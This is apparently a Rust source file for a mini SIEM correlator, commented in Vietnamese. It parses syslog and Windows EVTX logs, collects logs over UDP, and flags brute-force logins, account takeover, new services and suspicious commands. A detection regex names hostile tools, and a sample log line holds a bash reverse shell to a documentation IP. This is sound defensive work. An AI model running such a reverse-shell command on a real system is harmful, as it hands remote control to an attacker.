// Sang Bước 2 (bước cuối của mini-siem-correlator & khép lại Nhóm 4): bổ sung UDP Syslog Collector bất đồng bộ (tokio) lắng nghe log thời gian thực qua mạng (cổng mặc định 15514), tự động xuất toàn bộ cảnh báo ra tệp alerts.jsonl (JSON Lines chuẩn SIEM) và kèm lệnh send-demo để bắn chuỗi log tấn công qua UDP kiểm chứng ngay trên Windows.

use evtx::EvtxParser;
use regex::Regex;
use serde::Serialize;
use serde_json::Value;
use std::collections::{HashMap, VecDeque};
use std::env;
use std::error::Error;
use std::fs::{File, OpenOptions};
use std::io::{BufRead, BufReader, Write};
use std::time::{SystemTime, UNIX_EPOCH}; // [M] Lấy Unix timestamp thực tế cho chế độ listen & alerts.jsonl
use tokio::net::UdpSocket; // [M] Lắng nghe và gửi gói tin Syslog qua UDP

const BRUTE_THRESHOLD: usize = 5;
const BRUTE_WINDOW_SECS: i64 = 60;
const ALERTS_FILE: &str = "alerts.jsonl"; // [M] Tệp xuất cảnh báo chuẩn JSON Lines

#[derive(Debug, Clone)]
enum EventKind {
    AuthFailed,
    AuthSuccess,
    ServiceInstalled,
    SuspiciousCommand,
}

#[derive(Debug, Clone)]
struct SecurityEvent {
    timestamp_sec: i64,
    source: String,
    kind: EventKind,
    src_ip: Option<String>,
    user: Option<String>,
    detail: String,
}

#[derive(Debug, Serialize)]
struct SiemAlert {
    timestamp_sec: i64, // [M] Mốc thời gian phát sinh cảnh báo
    rule_id: &'static str,
    severity: &'static str,
    title: &'static str,
    source: String,
    src_ip: Option<String>,
    user: Option<String>,
    detail: String,
}

fn now_unix_secs() -> i64 {
    SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs() as i64)
        .unwrap_or(0)
}

// =========================================================================
// 1. CORRELATION ENGINE + XUẤT CẢNH BÁO RA ALERTS.JSONL
// =========================================================================
struct SiemCorrelator {
    failed_logins: HashMap<String, VecDeque<i64>>,
    brute_flagged_ips: HashMap<String, i64>,
    alert_writer: Option<File>, // [M] Ghi nối tiếp từng dòng JSON vào alerts.jsonl
    total_events: u64,
    total_alerts: u64,
}

impl SiemCorrelator {
    fn new(log_alerts_to_file: bool) -> Result<Self, Box<dyn Error>> {
        let alert_writer = if log_alerts_to_file {
            Some(
                OpenOptions::new()
                    .create(true)
                    .append(true)
                    .open(ALERTS_FILE)?,
            )
        } else {
            None
        };

        Ok(Self {
            failed_logins: HashMap::new(),
            brute_flagged_ips: HashMap::new(),
            alert_writer,
            total_events: 0,
            total_alerts: 0,
        })
    }

    fn emit_alert(&mut self, alert: SiemAlert) {
        self.total_alerts += 1;
        println!(
            "[ALERT][{}][{}] {} | ip={} user={} | {}",
            alert.severity,
            alert.rule_id,
            alert.title,
            alert.src_ip.as_deref().unwrap_or("-"),
            alert.user.as_deref().unwrap_or("-"),
            alert.detail
        );

        // [M] Ghi ra alerts.jsonl để nạp vào dashboard / Elastic / Splunk
        if let Some(file) = self.alert_writer.as_mut() {
            if let Ok(json_line) = serde_json::to_string(&alert) {
                let _ = writeln!(file, "{json_line}");
                let _ = file.flush();
            }
        }
    }

    fn process(&mut self, ev: SecurityEvent) {
        self.total_events += 1;

        match ev.kind {
            EventKind::AuthFailed => {
                if let Some(ip) = ev.src_ip.clone() {
                    let window = self.failed_logins.entry(ip.clone()).or_default();
                    window.push_back(ev.timestamp_sec);

                    while let Some(&front) = window.front() {
                        if ev.timestamp_sec - front > BRUTE_WINDOW_SECS {
                            window.pop_front();
                        } else {
                            break;
                        }
                    }

                    if window.len() == BRUTE_THRESHOLD {
                        self.brute_flagged_ips.insert(ip.clone(), ev.timestamp_sec);
                        self.emit_alert(SiemAlert {
                            timestamp_sec: ev.timestamp_sec,
                            rule_id: "SIGMA-AUTH-001",
                            severity: "HIGH",
                            title: "Brute-Force Login Detected",
                            source: ev.source,
                            src_ip: Some(ip),
                            user: ev.user,
                            detail: format!(
                                "{} lan dang nhap that bai trong <= {}s",
                                BRUTE_THRESHOLD, BRUTE_WINDOW_SECS
                            ),
                        });
                    }
                }
            }

            EventKind::AuthSuccess => {
                if let Some(ip) = ev.src_ip.clone() {
                    if let Some(&flagged_ts) = self.brute_flagged_ips.get(&ip) {
                        if ev.timestamp_sec - flagged_ts <= 300 {
                            self.emit_alert(SiemAlert {
                                timestamp_sec: ev.timestamp_sec,
                                rule_id: "SIGMA-AUTH-002",
                                severity: "CRITICAL",
                                title: "Successful Login After Brute-Force (Account Takeover)",
                                source: ev.source,
                                src_ip: Some(ip.clone()),
                                user: ev.user,
                                detail: ev.detail,
                            });
                            self.brute_flagged_ips.remove(&ip);
                        }
                    }
                }
            }

            EventKind::ServiceInstalled => {
                self.emit_alert(SiemAlert {
                    timestamp_sec: ev.timestamp_sec,
                    rule_id: "SIGMA-SVC-001",
                    severity: "MEDIUM",
                    title: "New System Service Installed (Persistence Check)",
                    source: ev.source,
                    src_ip: ev.src_ip,
                    user: ev.user,
                    detail: ev.detail,
                });
            }

            EventKind::SuspiciousCommand => {
                self.emit_alert(SiemAlert {
                    timestamp_sec: ev.timestamp_sec,
                    rule_id: "SIGMA-EXEC-001",
                    severity: "HIGH",
                    title: "Suspicious Command Execution",
                    source: ev.source,
                    src_ip: ev.src_ip,
                    user: ev.user,
                    detail: ev.detail,
                });
            }
        }
    }
}

// =========================================================================
// 2. PARSER CHO LINUX AUTH.LOG / SYSLOG (TEXT)
// =========================================================================
struct SyslogParser {
    re_failed: Regex,
    re_accepted: Regex,
    re_suspicious: Regex,
    re_service: Regex,
}

impl SyslogParser {
    fn new() -> Result<Self, Box<dyn Error>> {
        Ok(Self {
            re_failed: Regex::new(
                r"Failed password for (?:invalid user )?(\S+) from (\d+\.\d+\.\d+\.\d+)",
            )?,
            re_accepted: Regex::new(
                r"Accepted (?:password|publickey) for (\S+) from (\d+\.\d+\.\d+\.\d+)",
            )?,
            re_suspicious: Regex::new(
                r"(?i)(powershell\s+-enc|nc\s+-e|/bin/(?:ba)?sh\s+-i|mimikatz|chmod\s+\+s)",
            )?,
            re_service: Regex::new(r"(?i)(systemd.*Started|New service installed:\s*(\S+))")?,
        })
    }

    fn parse_line(&self, line: &str, ts: i64, source: &str) -> Option<SecurityEvent> {
        if let Some(cap) = self.re_failed.captures(line) {
            return Some(SecurityEvent {
                timestamp_sec: ts,
                source: source.to_string(),
                kind: EventKind::AuthFailed,
                user: Some(cap[1].to_string()),
                src_ip: Some(cap[2].to_string()),
                detail: line.trim().to_string(),
            });
        }
        if let Some(cap) = self.re_accepted.captures(line) {
            return Some(SecurityEvent {
                timestamp_sec: ts,
                source: source.to_string(),
                kind: EventKind::AuthSuccess,
                user: Some(cap[1].to_string()),
                src_ip: Some(cap[2].to_string()),
                detail: line.trim().to_string(),
            });
        }
        if self.re_suspicious.is_match(line) {
            return Some(SecurityEvent {
                timestamp_sec: ts,
                source: source.to_string(),
                kind: EventKind::SuspiciousCommand,
                user: None,
                src_ip: None,
                detail: line.trim().to_string(),
            });
        }
        if self.re_service.is_match(line) {
            return Some(SecurityEvent {
                timestamp_sec: ts,
                source: source.to_string(),
                kind: EventKind::ServiceInstalled,
                user: None,
                src_ip: None,
                detail: line.trim().to_string(),
            });
        }
        None
    }
}

// =========================================================================
// 3. CÁC LỆNH XỬ LÝ TỆP (SYSLOG, EVTX, DEMO)
// =========================================================================
fn cmd_syslog(path: &str) -> Result<(), Box<dyn Error>> {
    let parser = SyslogParser::new()?;
    let mut engine = SiemCorrelator::new(true)?;
    let reader = BufReader::new(File::open(path)?);
    let base_ts = now_unix_secs();

    println!("[SIEM SYSLOG] Dang quet tep '{path}' (xuat canh bao -> {ALERTS_FILE})...\n");
    for (idx, line) in reader.lines().enumerate() {
        let line = line?;
        if let Some(ev) = parser.parse_line(&line, base_ts + idx as i64 * 2, "syslog-file") {
            engine.process(ev);
        }
    }

    println!(
        "\n[TONG KET] Da xu ly {} su kien | Phat hien {} canh bao (-> {ALERTS_FILE}).",
        engine.total_events, engine.total_alerts
    );
    Ok(())
}

fn extract_evtx_event_id(data: &Value) -> Option<u64> {
    let id_val = &data["Event"]["System"]["EventID"];
    id_val
        .as_u64()
        .or_else(|| id_val["#text"].as_u64())
        .or_else(|| id_val.as_str().and_then(|s| s.parse().ok()))
}

fn cmd_evtx(path: &str) -> Result<(), Box<dyn Error>> {
    let mut parser = EvtxParser::from_path(path)?;
    let mut engine = SiemCorrelator::new(true)?;
    let base_ts = now_unix_secs();

    println!("[SIEM EVTX] Dang phan tich '{path}' (xuat canh bao -> {ALERTS_FILE})...\n");
    for (idx, record) in parser.records_json_value().enumerate() {
        let Ok(rec) = record else {
            continue;
        };
        let Some(event_id) = extract_evtx_event_id(&rec.data) else {
            continue;
        };
        let ed = &rec.data["Event"]["EventData"];
        let ts = base_ts + idx as i64;

        match event_id {
            4625 => engine.process(SecurityEvent {
                timestamp_sec: ts,
                source: "windows-evtx".to_string(),
                kind: EventKind::AuthFailed,
                src_ip: ed["IpAddress"].as_str().map(String::from),
                user: ed["TargetUserName"].as_str().map(String::from),
                detail: format!("EventID 4625 (Record #{})", rec.event_record_id),
            }),
            4624 => engine.process(SecurityEvent {
                timestamp_sec: ts,
                source: "windows-evtx".to_string(),
                kind: EventKind::AuthSuccess,
                src_ip: ed["IpAddress"].as_str().map(String::from),
                user: ed["TargetUserName"].as_str().map(String::from),
                detail: format!("EventID 4624 (Record #{})", rec.event_record_id),
            }),
            7045 | 4697 => {
                let svc = ed["ServiceName"]
                    .as_str()
                    .unwrap_or("unknown_service")
                    .to_string();
                let img = ed["ImagePath"]
                    .as_str()
                    .or_else(|| ed["ServiceFileName"].as_str())
                    .unwrap_or("-");
                engine.process(SecurityEvent {
                    timestamp_sec: ts,
                    source: "windows-evtx".to_string(),
                    kind: EventKind::ServiceInstalled,
                    src_ip: None,
                    user: None,
                    detail: format!("EventID {event_id}: Service='{svc}' Path='{img}'"),
                });
            }
            _ => {}
        }
    }

    println!(
        "\n[TONG KET] Da xu ly {} su kien EVTX | Phat hien {} canh bao (-> {ALERTS_FILE}).",
        engine.total_events, engine.total_alerts
    );
    Ok(())
}

const SAMPLE_ATTACK_LOGS: &[&str] = &[
    "Dec 18 08:40:01 srv sshd[101]: Failed password for root from 203.0.113.55 port 44101 ssh2",
    "Dec 18 08:40:03 srv sshd[102]: Failed password for root from 203.0.113.55 port 44102 ssh2",
    "Dec 18 08:40:05 srv sshd[103]: Failed password for admin from 203.0.113.55 port 44103 ssh2",
    "Dec 18 08:40:07 srv sshd[104]: Failed password for invalid user test from 203.0.113.55 port 44104 ssh2",
    "Dec 18 08:40:09 srv sshd[105]: Failed password for root from 203.0.113.55 port 44105 ssh2",
    "Dec 18 08:40:15 srv sshd[106]: Accepted password for root from 203.0.113.55 port 44106 ssh2",
    "Dec 18 08:40:20 srv sudo[201]: root : COMMAND=/bin/bash -i >& /dev/tcp/203.0.113.55/4444 0>&1",
    "Dec 18 08:40:25 srv systemd[1]: New service installed: backdoor_updater.service",
];

fn cmd_demo() -> Result<(), Box<dyn Error>> {
    let parser = SyslogParser::new()?;
    let mut engine = SiemCorrelator::new(true)?;
    let base_ts = now_unix_secs();

    println!("[SIEM DEMO] Dang phan tich chuoi tan cong gia lap (-> {ALERTS_FILE})...\n");
    for (idx, line) in SAMPLE_ATTACK_LOGS.iter().enumerate() {
        if let Some(ev) = parser.parse_line(line, base_ts + idx as i64 * 2, "demo") {
            engine.process(ev);
        }
    }

    println!(
        "\n[TONG KET] Da xu ly {} su kien | Phat hien {} canh bao (-> {ALERTS_FILE}).",
        engine.total_events, engine.total_alerts
    );
    Ok(())
}

// =========================================================================
// 4. [M] UDP SYSLOG COLLECTOR THỜI GIAN THỰC (TOKIO) & BỘ GỬI TEST
// =========================================================================
async fn cmd_listen(port: u16) -> Result<(), Box<dyn Error>> {
    let bind_addr = format!("127.0.0.1:{port}");
    let socket = UdpSocket::bind(&bind_addr).await?;
    let parser = SyslogParser::new()?;
    let mut engine = SiemCorrelator::new(true)?;

    println!("[SIEM COLLECTOR] Dang lang nghe UDP Syslog tai udp://{bind_addr}");
    println!("  Canh bao se duoc ghi tu dong vao '{ALERTS_FILE}'. Nhan Ctrl+C de dung...\n");

    let mut buf = vec![0u8; 4096];
    loop {
        let (len, peer) = socket.recv_from(&mut buf).await?;
        let raw = String::from_utf8_lossy(&buf[..len]);
        let ts = now_unix_secs();

        for line in raw.lines() {
            let trimmed = line.trim();
            if trimmed.is_empty() {
                continue;
            }
            let src = format!("udp:{peer}");
            if let Some(ev) = parser.parse_line(trimmed, ts, &src) {
                engine.process(ev);
            }
        }
    }
}

async fn cmd_send_demo(port: u16) -> Result<(), Box<dyn Error>> {
    let target = format!("127.0.0.1:{port}");
    let socket = UdpSocket::bind("127.0.0.1:0").await?;
    println!("[SEND-DEMO] Dang ban {} dong log syslog toi udp://{target}...", SAMPLE_ATTACK_LOGS.len());

    for line in SAMPLE_ATTACK_LOGS {
        socket.send_to(line.as_bytes(), &target).await?;
        tokio::time::sleep(std::time::Duration::from_millis(150)).await;
    }

    println!("[SEND-DEMO OK] Da gui xong! Kiem tra Terminal Collector va tep '{ALERTS_FILE}'.");
    Ok(())
}

#[tokio::main]
async fn main() -> Result<(), Box<dyn Error>> {
    let args: Vec<String> = env::args().skip(1).collect();
    let cmd = args.first().map(String::as_str).unwrap_or("demo");

    match cmd {
        "demo" => cmd_demo()?,
        "syslog" => {
            let path = args
                .get(1)
                .ok_or("Cach dung: cargo run -- syslog <duong_dan_auth.log>")?;
            cmd_syslog(path)?;
        }
        "evtx" => {
            let path = args
                .get(1)
                .ok_or("Cach dung: cargo run -- evtx <duong_dan_Security.evtx>")?;
            cmd_evtx(path)?;
        }
        "listen" => {
            let port: u16 = args.get(1).and_then(|s| s.parse().ok()).unwrap_or(15514);
            cmd_listen(port).await?;
        }
        "send-demo" => {
            let port: u16 = args.get(1).and_then(|s| s.parse().ok()).unwrap_or(15514);
            cmd_send_demo(port).await?;
        }
        _ => {
            println!("mini-siem-correlator v2 - EVTX + Syslog + UDP Collector + alerts.jsonl");
            println!("Cach dung:");
            println!("  1) Chay gia lap       : cargo run -- demo");
            println!("  2) Quet syslog        : cargo run -- syslog <auth.log>");
            println!("  3) Quet .evtx         : cargo run -- evtx <Security.evtx>");
            println!("  4) Collector realtime : cargo run -- listen [port_mac_dinh_15514]");
            println!("  5) Ban log test UDP   : cargo run -- send-demo [port_mac_dinh_15514]");
        }
    }
    Ok(())
}


// 3. Chạy và kiểm chứng trên 2 cửa sổ PowerShell
// Terminal 1 (Bật UDP Syslog Collector tại cổng 15514):
// cargo run -- listen 15514
// Terminal 2 (Bắn chuỗi log tấn công qua UDP và xem file alerts.jsonl sinh ra):
// cargo run -- send-demo 15514
// Get-Content alerts.jsonl